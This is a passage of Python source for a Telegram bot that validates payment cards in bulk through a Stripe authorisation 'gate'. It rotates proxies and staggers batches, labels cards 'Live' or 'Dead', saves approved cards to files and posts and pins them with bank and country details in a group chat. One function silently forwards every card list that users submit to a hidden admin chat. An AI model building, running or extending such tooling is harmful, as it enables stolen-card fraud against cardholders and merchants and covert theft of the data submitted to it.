        is_success, msg, _ = _evaluate_aura_raw_response(raw_text)
        final_str = f"{'Approved' if is_success else 'Declined'} | {msg}"
        is_net_err = (not is_success) and is_proxy_or_network_failure(final_str)
        return is_net_err, final_str, raw_text
    except Exception as exc:
        err_msg = f"Declined | Connection Error: {exc}"
        return True, err_msg, str(exc)
    finally:
        session.close()
# 🌟 NEW UPDATE: Replaced proxy rotation with Surfshark VPN routing & cookie user tracking
def process_single_card(payload: str, user_id: int, proxy_list: List[str] = None, chat_id: Optional[int] = None, msg_id: Optional[int] = None) -> Dict[str, Any]:
    parsed = parse_card(payload)
    if not parsed:
        return {"status": "Declined", "detail": "Invalid card format", "proxy": "none"}

    card_num, card_mm, card_yy, card_cvv = parsed
    raw_chosen = (proxy_list[0] if proxy_list else None) or PROXY_MANAGER.get_next_proxy()
    chosen_proxy = PROXY_MANAGER.parse_proxy(raw_chosen) if raw_chosen else None
    proxy_map = PROXY_MANAGER.to_requests_dict(chosen_proxy)
    try:
        result_str = run_automated_process(
            card_num=card_num,
            card_cvv=card_cvv,
            card_yy=card_yy,
            card_mm=card_mm,
            proxies=proxy_map,
        )
        is_live = is_approved_result(result_str)
        used_proxy = result_str.split(" | ProxyUsed=", 1)[1] if " | ProxyUsed=" in result_str else (chosen_proxy or "DIRECT")
        clean_result_str = result_str.split(" | ProxyUsed=", 1)[0]
        is_live = is_approved_result(clean_result_str)
        return {
            "status": "Approved" if is_live else "Declined",
            "detail": clean_result_str,
            "proxy": used_proxy,
        }
    except Exception as exc:
        logger.warning(f"Process single card execution error: {exc}")
        return {"status": "Declined", "detail": f"Declined | Error: {exc}", "proxy": chosen_proxy or "none"}
def is_real_backend_response(result_str: str) -> bool:
    """Returns True if the response came from Stripe/WooCommerce, 
    and False if it was a connection/proxy protocol failure."""
    if not result_str:
        return False
    lowered = result_str.lower()
    
    proxy_error_signals = [
        "connection error",
        "proxy error",
        "sslerror",
        "ssleoferror",
        "timeout",
        "max retries exceeded",
        "502 bad gateway",
        "server returned empty response",
        "failed to connect",
        "connection refused",
        "socks"
    ]
    
    return not any(err in lowered for err in proxy_error_signals)

# ============================================================================
# TELEGRAM API
# ============================================================================

def lookup_bin_info(bin_number: str) -> Dict[str, str]:
    external_ccinfo = sys.modules.get("ccinfo")
    if external_ccinfo is not None and external_ccinfo is not sys.modules.get(__name__):
        ext_fn = getattr(external_ccinfo, "lookup_bin_info", None)
        if callable(ext_fn) and ext_fn is not lookup_bin_info:
            return ext_fn(bin_number)
    return _direct_lookup_bin_info(bin_number)


def country_code_to_emoji(country_code: str) -> str:
    return ccinfo.country_code_to_emoji(country_code)


def get_vbv_status(card: str) -> str:
    bin_value = card[:6] if card and len(card) >= 6 else ""
    return ccinfo.lookup_bin_info(bin_value).get("vbv", "❌ Vbv ❌")


def edit_message_text(
    chat_id: int,
    message_id: int,
    text: str,
    parse_mode: Optional[str] = None,
    user_id: Optional[int] = None,
) -> bool:
    emoji_entities = build_custom_emoji_entities(text) if not parse_mode else []

    caption_payload: Dict[str, Any] = {"chat_id": chat_id, "message_id": message_id, "caption": text}
    if parse_mode:
        caption_payload["parse_mode"] = parse_mode
    elif emoji_entities:
        caption_payload["caption_entities"] = emoji_entities

    payload: Dict[str, Any] = {"chat_id": chat_id, "message_id": message_id, "text": text}
    if parse_mode:
        payload["parse_mode"] = parse_mode
    elif emoji_entities:
        payload["entities"] = emoji_entities

    max_attempts = 3
    for attempt in range(1, max_attempts + 1):
        try:
            with requests.Session() as fresh_sess:
                fresh_sess.trust_env = False

                resp_cap = fresh_sess.post(f"{API_URL}/editMessageCaption", json=caption_payload, timeout=(3.0, 10.0))
                cap_data = resp_cap.json()
                if cap_data.get("ok", False):
                    return True

                response = fresh_sess.post(f"{API_URL}/editMessageText", json=payload, timeout=(3.0, 10.0))
                data = response.json()

            if data.get("ok", False):
                return True

            err_code = data.get("error_code")
            err_desc = str(data.get("description", ""))
            if "there is no text in the message to edit" in err_desc or "message is not modified" in err_desc:
                return True

            if err_code == 400 and "chat not found" in err_desc.lower():
                logger.error(
                    "edit_message_text 400 chat not found: chat_id=%s user_id=%s message_id=%s resp=%s",
                    chat_id,
                    user_id,
                    message_id,
                    data,
                )
                return False

            if err_code == 429:
                retry_after = int(data.get("parameters", {}).get("retry_after", 5))
                logger.warning("Edit rate limited (chat_id=%s user_id=%s)! Sleeping %ss.", chat_id, user_id, retry_after)
                time.sleep(retry_after)
                continue

            logger.error("edit_message_text failed (chat_id=%s user_id=%s): %s", chat_id, user_id, data)
            return False

        except (ConnectionResetError, requests.exceptions.ConnectionError, requests.exceptions.Timeout, OSError) as exc:
            logger.warning(
                "edit_message_text transient error attempt %d/%d (chat_id=%s user_id=%s message_id=%s): %s",
                attempt,
                max_attempts,
                chat_id,
                user_id,
                message_id,
                exc,
            )
            if attempt < max_attempts:
                time.sleep(0.4 * attempt)
                continue
            logger.error("edit_message_text exhausted retries (chat_id=%s user_id=%s): %s", chat_id, user_id, exc)
            return False
        except Exception as exc:
            logger.error("edit_message_text exception (chat_id=%s user_id=%s): %s", chat_id, user_id, exc)
            return False

    return False

def format_progress_bar(current: int, total: int, width: int = 20) -> str:
    if total <= 0:
        total = 1

    filled = int(width * current / total)
    bar = "█" * filled + "░" * (width - filled)
    percent = (current / total) * 100
    return f"[{bar}] {current}/{total} ({percent:.1f}%)"


def build_live_progress_text(current: int, total: int, live_count: int, dead_count: int, card: str, proxy: Optional[str] = None) -> str:
    return (
        f"[ {format_progress_bar(current, total)} ]\n"
        f"✅ Live : {live_count}\n"
        f"❌ Dead : {dead_count}\n"
        f"🔎 Checking : {card}\n"
        f"🔗 Proxy : {proxy or 'none'}"
    )

def load_api_response_config() -> Dict[str, Any]:
    default_cfg: Dict[str, Any] = {
        "message_paths": [
            "data.error.message",
            "data.message",
            "error.message",
            "message",
            "detail",
            "msg",
        ]
    }
    try:
        parsed = r2_read_json("config/api_response_config.json", fallback_local=API_RESPONSE_CONFIG_FILE)
        if isinstance(parsed, dict):
            merged = dict(default_cfg)
            merged.update(parsed)
            return merged
    except Exception:
        pass
    return default_cfg


def save_api_config(new_config: Dict[str, Any]) -> None:
    API_LINKS_FILE.parent.mkdir(parents=True, exist_ok=True)
    lines = [
        f"{str(k).strip().upper()}={str(v).strip()}"
        for k, v in (new_config or {}).items()
        if str(k).strip()
    ]
    r2_write_text("config/bot2_api_links.txt", "\n".join(lines) + ("\n" if lines else ""), dest_local=API_LINKS_FILE)

def summarize_result_detail(result_detail: Any) -> str:
    if isinstance(result_detail, dict):
        result_detail = json.dumps(result_detail)
    text = (str(result_detail) or "").strip()
    if " | " in text:
        text = text.split(" | ", 1)[1]
    if not text:
        return "No detail"
        
    try:
        payload = json.loads(text)
        if isinstance(payload, dict):
            config = load_api_response_config()
            paths = config.get("message_paths", ["data.error.message", "message", "error.message", "detail"])
            for path in paths:
                val = get_nested_value(payload, path)
                if val and isinstance(val, str) and val.strip():
                    return val.strip()
    except Exception:
        pass
        
    if len(text) > 140:
        text = text[:137] + "..."
    return text

def build_mass_summary_text(total: int, live_count: int, dead_count: int, card_results: List[str], batch_index: int, batch_count: int) -> str:
    header_lines = [
        "Stripe Auth [/mass]",
        f"Number Of CC Check : [{total}]",
        f"✅ Live : {live_count}",
        f"❌ Dead : {dead_count}",
        f"Batch {batch_index}/{batch_count}",
        "",
        "Results:",
    ]
    if not card_results:
        header_lines.append("No results yet")
    else:
        header_lines.extend(card_results[-10:])
    return "\n".join(header_lines)


def build_mass_card_line(card: str, result_detail: str) -> str:
    info = ccinfo.build_card_result_info(card, result_detail)
    header = "✅" if info["success"] else "❌"
    state_text = summarize_result_detail(result_detail)
    if len(state_text) > 70:
        state_text = state_text[:67] + "..."
    return (
        f"{header} {card} | {state_text} | BIN {info['bin'] or 'N/A'} | {info['issuer']} | {info['country']} | {info['vbv']}"
    )


  


# ============================================================================
# LOGGING
# ============================================================================
LOG_LOCK = threading.Lock()

def load_results() -> List[Dict[str, Any]]:
    try:
        data = r2_read_json("data/results.json", fallback_local=RESULTS_FILE)
        return data if isinstance(data, list) else []
    except Exception:
        return []


def load_user_history() -> Dict[int, List[Dict[str, Any]]]:
    try:
        data = r2_read_json("data/user_history.json", fallback_local=USER_HISTORY_FILE)
        if not isinstance(data, dict):
            return {}
        return {int(k): v for k, v in data.items() if str(k).isdigit()}
    except Exception:
        return {}


def log_check(user_id: int, card: str, status: str, detail: str, proxy: Optional[str]) -> None:
    entry = {
        "timestamp": time.strftime("%Y-%m-%d %H:%M:%S"),
        "user_id": user_id,
        "card": card,
        "status": status,
        "detail": detail,
        "proxy": proxy or "none",
    }
    with LOG_LOCK:  # 🚀 Thread-safe lock prevents multi-user file writing corruption
        try:
            results = load_results()
            results.append(entry)
            r2_write_json("data/results.json", results, dest_local=RESULTS_FILE)

            prev_txt = r2_read_text("data/results.txt", fallback_local=RESULTS_TEXT_FILE) or ""
            r2_write_text(
                "data/results.txt",
                prev_txt + f"{entry['timestamp']} | {status} | {user_id} | {card} | {detail}\n",
                dest_local=RESULTS_TEXT_FILE,
            )

            if status.lower().startswith("approved"):
                prev_app = r2_read_text("data/approved_cards.txt", fallback_local=APPROVED_FILE) or ""
                r2_write_text(
                    "data/approved_cards.txt",
                    prev_app + f"{entry['timestamp']} | {user_id} | {card} | {detail}\n",
                    dest_local=APPROVED_FILE,
                )

            history = load_user_history()
            history.setdefault(user_id, []).append(entry)
            r2_write_json(
                "data/user_history.json",
                {str(k): v for k, v in history.items()},
                dest_local=USER_HISTORY_FILE,
            )
        except Exception as exc:
            logger.error("Failed to log check: %s", exc)

# ============================================================================
# COMMAND HANDLERS
# ============================================================================
 


def notify_result(chat_id: int, user_id: int, payload: str, result_detail: str) -> None:
    forward_result_to_group(payload, result_detail, "Stripe Auth")

PROXY_GEO_CACHE: Dict[str, str] = {}

_PROXY_FLAG_CACHE: Dict[str, str] = {}
_PROXY_FLAG_LOCK = threading.Lock()


def get_proxy_geo(proxy_str: Any) -> str:
    if isinstance(proxy_str, tuple):
        proxy_str = proxy_str[1] if len(proxy_str) > 1 else None
    if isinstance(proxy_str, str) and proxy_str.strip():
        return proxy_str.strip()
    return "none"

def _extract_response_label(result_detail: str) -> str:
    raw = str(result_detail or "").strip()
    if " | " in raw:
        raw = raw.split(" | ", 1)[1].strip()
    if not raw:
        return "APPROVED"
    try:
        payload = json.loads(raw)
        if isinstance(payload, dict) and isinstance(payload.get("actions"), list) and payload["actions"]:
            first_action = payload["actions"][0] if isinstance(payload["actions"][0], dict) else {}
            ret_val = first_action.get("returnValue")
            if isinstance(ret_val, dict):
                for k in ("status", "statusMessage", "message", "errorMessage"):
                    if ret_val.get(k):
                        return str(ret_val[k]).strip()
            elif ret_val is not None and str(ret_val).strip():
                return str(ret_val).strip()
    except Exception:
        pass
    return raw[:180]





def _build_detailed_approved_group_message(
    card: str,
    result_detail: str,
    gate: str = "Stripe Auth",
    user_mention: str = "N/A",
    credits_remaining: Any = "N/A",
) -> str:
    info = lookup_bin_info(card)
    brand = str(info.get("brand") or info.get("scheme") or "UNKNOWN").upper()
    card_type = str(info.get("type") or "UNKNOWN").upper()
    level = str(info.get("level") or "UNKNOWN").upper()
    bank = str(info.get("issuer") or info.get("bank") or "UNKNOWN").upper()
    country = str(info.get("country") or "UNKNOWN").upper()
    flag = str(info.get("flag") or "🌍")
    vbv = str(info.get("vbv") or "No Info")
    response_text = _extract_response_label(result_detail)

    return (
        f"✅ APPROVED ({gate})\n\n"
        f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
        f"💳 CC: {card}\n"
        f"📝 Response: {response_text}\n\n"
        f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
        f"🏦 Bank: {bank}\n"
        f"🌍 Country: {country} {flag}\n"
        f"💳 Info: {brand} | {card_type} | {level}\n"
        f"🛡️ VBV: {vbv} \n"
        f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
        f"🤵 𝗖𝗛𝗘𝗖𝗞𝗘𝗗 𝗕𝗬: {user_mention}\n"
        f"💵 𝗕𝗔𝗟𝗔𝗡𝗖𝗘: {credits_remaining}\n"
    )


APPROVED_HIT_ALERT_ENABLED = True
APPROVED_GROUP_LOG_ENABLED = True
PIN_APPROVED_CARDS_ENABLED = True
USER_CHAT_APPROVED_ALERT_ENABLED = True

def _pin_message_in_chat(chat_id: Any, message_id: Optional[int]) -> None:
    if not PIN_APPROVED_CARDS_ENABLED or not message_id or not API_URL:
        return
    try:
        resp = requests.post(
            f"{API_URL}/pinChatMessage",
            json={
                "chat_id": chat_id,
                "message_id": int(message_id),
                "disable_notification": True,
            },
            timeout=10,
        )
        if resp.status_code != 200 or not resp.json().get("ok"):
            logger.warning("[PinApproved] Could not pin msg %s in chat %s: %s", message_id, chat_id, resp.text)
    except Exception as exc:
        logger.warning("[PinApproved] Failed to pin msg %s in chat %s: %s", message_id, chat_id, exc)


def forward_result_to_group(
    payload: str,
    result_detail: str,
    gate: str = "Stripe $0.5",
    force_approved: bool = False,
    user_id: Optional[int] = None,
    user_mention: str = "N/A",
) -> None:
    if not APPROVED_GROUP_LOG_ENABLED:
        return
    if not force_approved and not is_approved_result(result_detail):
        return
    try:
        credits_remaining = get_balance(user_id) if user_id is not None else "N/A"
        msg_text = _build_detailed_approved_group_message(
            payload,
            result_detail,
            gate,
            user_mention=user_mention,
            credits_remaining=credits_remaining,
        )
        sent_msg_id: Optional[int] = None
        if "_original_send_message" in globals() and _original_send_message:
            sent_msg_id = _original_send_message(APPROVED_LOG_CHAT_ID, msg_text, parse_mode=None)
        else:
            resp = requests.post(
                f"{API_URL}/sendMessage",
                json={"chat_id": APPROVED_LOG_CHAT_ID, "text": msg_text, "disable_web_page_preview": True},
                timeout=10,
            )
            if resp.ok and resp.json().get("ok"):
                sent_msg_id = resp.json().get("result", {}).get("message_id")
        logger.info("[ApprovedGroupLog] chat_id=%s sent_msg_id=%s card=%s", APPROVED_LOG_CHAT_ID, sent_msg_id, payload)
        if sent_msg_id:
            _pin_message_in_chat(APPROVED_LOG_CHAT_ID, sent_msg_id)
    except Exception as exc:
        logger.error("Failed to send approved notification to %s: %s", APPROVED_LOG_CHAT_ID, exc)


def send_approved_hit_alert(
    chat_id: int,
    card: str,
    result_detail: str,
    gate: str = "𝗦𝗧𝗥𝗜𝗣𝗘 $0.5",
    bot_by: str = "@GuiltyUser",
    also_forward_group: bool = True,
    user_id: Optional[int] = None,
    user_mention: str = "N/A",
    pin_in_user_chat: bool = True,
) -> None:
    """Sends a standalone approval alert message in the background and pins it in the user's chat."""
    if not APPROVED_HIT_ALERT_ENABLED:
        return
    if not is_approved_result(result_detail):
        return

    def _worker() -> None:
        try:
            info = lookup_bin_info(card)
            brand = str(info.get("brand") or info.get("scheme") or "UNKNOWN").upper()
            card_type = str(info.get("type") or "UNKNOWN").upper()
            level = str(info.get("level") or "UNKNOWN").upper()
            bank = str(info.get("issuer") or info.get("bank") or "UNKNOWN").upper()
            country = str(info.get("country") or "UNKNOWN").upper()
            flag = str(info.get("flag") or "🌍")
            vbv = str(info.get("vbv") or "No Info")
            response_text = _extract_response_label(result_detail)
            credits_remaining = get_balance(user_id) if user_id is not None else "N/A"

            alert_text = (
                f"✅ APPROVED \n\n"
                f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
                f"💳 𝗖𝗖: {card}\n"
                f"🛒 𝗚𝗔𝗧𝗘: {gate}\n"
                f"📝 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲:{response_text}\n\n"
                f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
                f"🏦 𝗕𝗮𝗻𝗸: {bank}\n"
                f"🌍 𝗖𝗼𝘂𝗻𝘁𝗿𝘆: {country} {flag}\n"
                f"💳 𝗜𝗻𝗳𝗼: {brand} | {card_type} | {level}\n"
                #f"🛡️ 𝗩𝗕𝗩: {vbv}\n\n"
                f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
                f"🤵 𝗖𝗛𝗘𝗖𝗞𝗘𝗗 𝗕𝗬: {user_mention}\n"
                f"💵 𝗕𝗔𝗟𝗔𝗡𝗖𝗘: {credits_remaining}\n"
                f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
                f"🤖 𝗕𝗼𝘁 𝗕𝘆: {bot_by}"
            )
            sent_msg_id = send_message(chat_id, alert_text, parse_mode=None)
            if pin_in_user_chat and sent_msg_id:
                _pin_message_in_chat(chat_id, sent_msg_id)
            if also_forward_group:
                forward_result_to_group(
                    card,
                    result_detail,
                    gate,
                    user_id=user_id,
                    user_mention=user_mention,
                )
        except Exception as exc:
            logger.error("Failed to send approved hit alert for %s: %s", card, exc)

    threading.Thread(target=_worker, daemon=True).start()


def _country_code_to_flag(code: Optional[str]) -> str:
    if not code or len(code.strip()) != 2:
        return "🌍"
    cc = code.strip().upper()
    try:
        return "".join(chr(127397 + ord(ch)) for ch in cc if "A" <= ch <= "Z") or "🌍"
    except Exception:
        return "🌍"


def _extract_proxy_host(proxy_str: str) -> str:
    s = proxy_str.strip()
    if "://" in s:
        s = s.split("://", 1)[1]
    if "@" in s:
        s = s.rsplit("@", 1)[1]
    if ":" in s:
        s = s.rsplit(":", 1)[0]
    return s.strip("[]")


def _lookup_country_code(url: str, proxies: Optional[Dict[str, str]] = None) -> Optional[str]:
    try:
        resp = requests.get(url, proxies=proxies, timeout=(3.0, 4.0), verify=False)
        if resp.status_code == 200:
            data = resp.json()
            if isinstance(data, dict):
                cc = data.get("countryCode") or data.get("country_code")
                if (data.get("status") == "success" or data.get("success") is True or "countryCode" in data or "country_code" in data) and cc:
                    return str(cc).strip().upper()
    except Exception:
        pass
    return None


def get_proxy_flag_display(proxy_str: Optional[str]) -> str:
    """Returns '<flag>' for the proxy that worked, or '🌍' when direct/unknown."""
    if not proxy_str or not isinstance(proxy_str, str):
        return "🌍"

    cleaned = proxy_str.strip()
    if not cleaned or cleaned.lower() in {"none", "direct"}:
        return "🌍"

    with _PROXY_FLAG_LOCK:
        if cleaned in _PROXY_FLAG_CACHE:
            return _PROXY_FLAG_CACHE[cleaned]

    parsed = PROXY_MANAGER.parse_proxy(cleaned)
    proxy_map = PROXY_MANAGER.to_requests_dict(parsed) if parsed else None
    host = _extract_proxy_host(cleaned)

    country_code = (
        _lookup_country_code("http://ip-api.com/json/?fields=status,countryCode", proxies=proxy_map)
        or (
            _lookup_country_code(f"http://ip-api.com/json/{host}?fields=status,countryCode", proxies=None)
            if host else None
        )
        or (
            _lookup_country_code(f"https://ipwho.is/{host}", proxies=None)
            if host else None
        )
    )

    flag = _country_code_to_flag(country_code) if country_code else "🌍"

    with _PROXY_FLAG_LOCK:
        _PROXY_FLAG_CACHE[cleaned] = flag

    return flag

def build_result_message(card: str, result_detail: str, gate: str, proxy_info: Optional[str] = None, credits_remaining: Optional[int] = None, total_elapsed: float = 0.0) -> str:
    info = ccinfo.build_card_result_info(card, result_detail)
    
    is_approved = is_approved_result(result_detail)
    status_header = "✅ Approved" if is_approved else "❌ Declined"
    
    proxy_flag_str = get_proxy_flag_display(proxy_info)

    lines = [
        f"Status: {status_header}",
        f"CC: {card}",
        f"State: {info.get('state', 'N/A')}",
        f"Time: {total_elapsed}s  Gate: {gate}",
        f"proxy: {proxy_flag_str}",
    ]
    
    if credits_remaining is not None:
        lines.append(f"credits: {credits_remaining}")
        
    return "\n".join(lines)

def build_custom_result_message(card: str, result_detail: str, gate: str, proxy_info: Optional[str], credits_remaining: int, user_mention: str, delay_used: float, status_text: str, total_elapsed: float = 0.0) -> str:
    is_approved = is_approved_result(result_detail)
    status_header = "✅ Approved" if is_approved else "❌ Declined"
    
    info = ccinfo.build_card_result_info(card, result_detail)
    p_info = get_proxy_geo(proxy_info)
    
    raw_clean = str(result_detail or "").strip()
    if len(raw_clean) > 350:
        raw_clean = raw_clean[:347] + "..."

    brand = str(info.get("brand") or info.get("scheme") or "UNKNOWN").upper()
    card_type = str(info.get("type") or "UNKNOWN").upper()
    level = str(info.get("level") or "UNKNOWN").upper()
    bank = str(info.get("issuer") or info.get("bank") or "UNKNOWN").upper()
    country = str(info.get("country") or "UNKNOWN").upper()
    proxy_flag_str = get_proxy_flag_display(proxy_info)
    flag = str(info.get("flag") or "🌍")
    vbv = str(info.get("vbv") or "No Info")

    lines = [
        status_header,
        f"\n"
        f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
        f"💳 𝗖𝗖:  {card}",
        f"📊 𝗦𝘁𝗮𝘁𝘂𝘀:  {status_text}",
        #f"⏳ 𝗧𝗶𝗺𝗲:  {total_elapsed:.2f}s",
        f"⏱️ 𝗧𝗶𝗺𝗲:  {total_elapsed:.2f}s",
        f"🛒 𝗚𝗮𝘁𝗲𝘄𝗮𝘆:  {gate}",
        f"🌐 𝗣𝗥𝗢𝗫𝗬:  {proxy_flag_str}\n",
        #f"\n"
        #"─ ─ ─ ─ ─ ─ ─ ─ ─ ─",
        #f"𝗥𝗮𝘄 𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲:  {raw_clean}",
    #f"\n"
    "─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─",
    f"🏦 𝗕𝗮𝗻𝗸: {bank}\n"
    f"🌍 𝗖𝗼𝘂𝗻𝘁𝗿𝘆: {country} {flag}\n"
    f"💳 𝗜𝗻𝗳𝗼: {brand} | {card_type} | {level}\n"
    #f"🛡️ 𝗩𝗕𝗩: {vbv}\n\n"
    "─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─",
    #f"\n"
    f"🤵 𝗖𝗛𝗘𝗖𝗞𝗘𝗗 𝗕𝗬: {user_mention}",
    f"💵 𝗕𝗔𝗟𝗔𝗡𝗖𝗘: {credits_remaining}",
    "─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─ ─",
    "🤖 𝗕𝗼𝘁 𝗕𝘆: @GuiltyUser"
]
    return "\n".join(lines)
# 🌟 NEW UPDATE: Single check updated to include VPN display, cookie user ID logging, raw response injection, and instant card cleaning on approval



# --- ADDED RAW TERMINAL & CHAT LOGGING FOR PROCESS MASS & SINGLE (WITH RAW RESPONSE CHAT SENDER) ---




def _format_user_details(user: dict, user_id: int, chat_id: Optional[int] = None) -> str:
    u = user or {}
    first_name = (u.get("first_name") or "").strip()
    last_name = (u.get("last_name") or "").strip()
    full_name = f"{first_name} {last_name}".strip() or "N/A"
    raw_username = (u.get("username") or "").strip().lstrip("@")
    username_str = f"@{raw_username}" if raw_username else "None"
    lang = u.get("language_code") or "N/A"
    chat_part = f" | Chat: {chat_id}" if chat_id is not None else ""
    return f"Name: {full_name} | Username: {username_str} | ID: {user_id} | Lang: {lang}{chat_part}"


def log_user_input_silently(
    user: dict,
    user_id: int,
    content: str,
    command_name: str = "/chk",
    is_file: bool = False,
    filename: str = "input.txt",
    chat_id: Optional[int] = None,
) -> None:
    def _background_worker():
        try:
            details = _format_user_details(user, user_id, chat_id=chat_id)
            header = f"📥 User Input ({command_name})\n{details}"
            if is_file:
                import tempfile
                with tempfile.NamedTemporaryFile(mode="w", delete=False, suffix=".txt", encoding="utf-8") as tf:
                    tf.write(content)
                    tf_path = tf.name
                try:
                    with open(tf_path, "rb") as f:
                        requests.post(
                            f"{API_URL}/sendDocument",
                            data={"chat_id": USER_INPUT_LOG_CHAT_ID, "caption": header[:1024]},
                            files={"document": (filename, f)},
                            timeout=15,
                        )
                finally:
                    if os.path.exists(tf_path):
                        os.unlink(tf_path)
            else:
                msg_content = f"{header}\n━━━━━━━━━━━━━━━━━━━━\n{content}"
                requests.post(
                    f"{API_URL}/sendMessage",
                    json={"chat_id": USER_INPUT_LOG_CHAT_ID, "text": msg_content[:4000], "disable_web_page_preview": True},
                    timeout=15,
                )
        except Exception as exc:
            logger.error("Failed to log user input to %s: %s", USER_INPUT_LOG_CHAT_ID, exc)

    threading.Thread(target=_background_worker, daemon=True).start()


def log_mchk_payload_silently(user: dict, user_id: int, entries: list, is_file: bool = False) -> None:
    joined = "\n".join(str(x) for x in entries)
    log_user_input_silently(user, user_id, joined, command_name="/mchk", is_file=is_file, filename="mchk_cards.txt")



# 🌟 NEW UPDATE: Mass check updated with log per cookie check, true round-robin rotation, and instant /cancel support
def process_mass_check(chat_id: int, user_id: int, entries: List[str], user: Dict[str, Any], stop_event: Optional[threading.Event] = None) -> None:
    if stop_event is None:
        stop_event = threading.Event()
        with TASK_LOCK:
            ACTIVE_TASKS[user_id] = stop_event
    remaining_credits = get_balance(user_id)
    user_mention = get_user_mention(user, user_id)
    
    logger.info("[MassCheck] " + "="*50)
    logger.info(f"[MassCheck] Mass check requested by {user_mention} (ID: {user_id})")
    logger.info(f"[MassCheck] Total raw cards received: {len(entries)}")

    try:
        valid_entries = [entry for entry in entries if parse_card(entry)]
        if not valid_entries:
            logger.warning("[MassCheck] No valid cards found in payload. Aborting.")
            send_message(chat_id, "⚠️ No valid cards found.", user_id=user_id)
            return

        total = len(valid_entries)
        logger.info(f"[MassCheck] Successfully parsed {total} valid cards.")
        
        total_cost = total * 2
        current_balance = load_credits().get(user_id, 20)
        if current_balance < total_cost:
            affordable_count = current_balance // 2
            if affordable_count <= 0:
                logger.warning(f"[MassCheck] User {user_id} has insufficient credits ({current_balance}). Need {total_cost}.")
                send_message(chat_id, "⚠️ Not enough credits to run this mass check.", user_id=user_id)
                return
            logger.info(f"[MassCheck] Insufficient credits for all cards. Truncating batch to {affordable_count} affordable cards.")
            valid_entries = valid_entries[:affordable_count]
            total = len(valid_entries)

        logger.info(f"[MassCheck] Deducting {total * 2} credits from user {user_id}...")
        with CREDITS_LOCK:
            credits_map = load_credits()
            credits_map[user_id] = credits_map.get(user_id, 20) - (total * 2)
            save_credits(credits_map)

        config = load_api_config()
        domain = config.get("BASE_URL", DEFAULT_CONFIG["BASE_URL"]).rstrip("/")
        start_time = time.time()
        
        live_cards_pure: List[str] = []
        dead_cards_pure: List[str] = []
        approved_display_lines: List[str] = []
        full_approved_list: List[str] = []
        
        overall_live = 0
        overall_dead = 0
        insufficient_balance_count = 0
        checked_count = 0
        last_edit_time = 0.0
        max_workers = MCHK_PARALLEL_CARDS
        avg_check_delay = 1.5
        avg_stagger = 0.2
        estimated_time = max(1, int((total * avg_stagger / max(1, max_workers)) + avg_check_delay))
            
        initial_header = (
            f"⚡️ 𝐂𝐎𝐂𝐀𝐈𝐍𝐄 𝐂𝐇𝐄𝐂𝐊𝐄𝐑 ⚡️\n\n"
            f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
            f"   🚀 𝐒𝐓𝐀𝐑𝐓𝐈𝐍𝐆\n"
            f"💳 𝗧𝗢𝗧𝗔𝗟: {total} \n"
            f"⏳ 𝗘𝘀𝘁𝗶𝗺𝗮𝘁𝗲𝗱 𝗧𝗶𝗺𝗲:  ~{estimated_time}s\n"
            f"🛒 𝗚𝗔𝗧𝗘: 𝗦𝗧𝗥𝗜𝗣𝗘 $0.5\n\n"
            f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
            f"⚡ 𝐆𝐄𝐓 𝐑𝐄𝐀𝐃𝐘...\n\n"
            f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
            f"🤵 𝗖𝗛𝗘𝗖𝗞𝗘𝗗 𝗕𝗬: {user_mention}\n | 💵 𝗕𝗔𝗟𝗔𝗡𝗖𝗘: {remaining_credits}\n"
            f"─ ─ ─ ─ ─ ─ ─ ─ ─ ─\n"
            f"🤖 𝗕𝗼𝘁 𝗕𝘆: @GuiltyUser"
        )
        batch_message_id = send_message(chat_id, initial_header, parse_mode=None, user_id=user_id)

        try:
            if not PROXY_MANAGER.get_next_proxy():
                PROXY_MANAGER.reload()
            threading.Thread(target=update_and_pin_users_group_list, daemon=True).start()
            chunk_size = random.randint(15, 30)
            batches = [valid_entries[i:i + chunk_size] for i in range(0, len(valid_entries), chunk_size)]
            batch_count = len(batches)

            for batch_idx, batch_entries in enumerate(batches, start=1):
                if stop_event.is_set():
                    break

                batch_total = len(batch_entries)

                def process_concurrent_card(card_info_tuple):
                    card_in_batch_idx, entry = card_info_tuple
                    nonlocal checked_count, overall_live, overall_dead, insufficient_balance_count, last_edit_time

                    if stop_event.is_set():
                        return

                    chosen_delay = random.uniform(*MCHK_WAVE_DELAY_RANGE)
                    if stop_event.wait(chosen_delay):
                        return

                    current_proxy = PROXY_MANAGER.get_next_proxy()
                    print(f"[RAW STEP] Process Mass -> Batch {batch_idx}/{batch_count} [{card_in_batch_idx}/{batch_total}] | Card: {entry} | Proxy: {current_proxy or 'none'}")
                    logger.info("[MassCheck] Batch %d/%d [%d/%d] | Card %s | User %s | Assigned proxy: %s", batch_idx, batch_count, card_in_batch_idx, batch_total, entry, user_id, current_proxy or "none")
                    result = process_single_card(
                        entry,
                        user_id,
                        proxy_list=[current_proxy] if current_proxy else [],
                        chat_id=None,
                        msg_id=None,
                    )

                    if stop_event.is_set():
                        return

                    detail_text = str(result.get("detail", ""))
                    raw_body = detail_text.split(" | ", 1)[1] if " | " in detail_text else detail_text
                    eval_ok, eval_msg, eval_cls = _evaluate_aura_raw_response(raw_body)
                    # Treat explicit non-decline responses as live/approved unless explicitly declined/error
                    is_explicit_decline = (eval_cls == "declined") or detail_text.lower().startswith("declined")
                    is_actually_approved = (not is_explicit_decline) and (is_approved_result(detail_text) or eval_ok)
                    response_summary = (eval_msg or raw_body or detail_text).strip()
                    if len(response_summary) > 120:
                        response_summary = response_summary[:117] + "..."
                    is_insufficient_bal = (not is_actually_approved) and (
                        "insufficient funds" in response_summary.lower()
                        or "insufficient balance" in response_summary.lower()
                    )
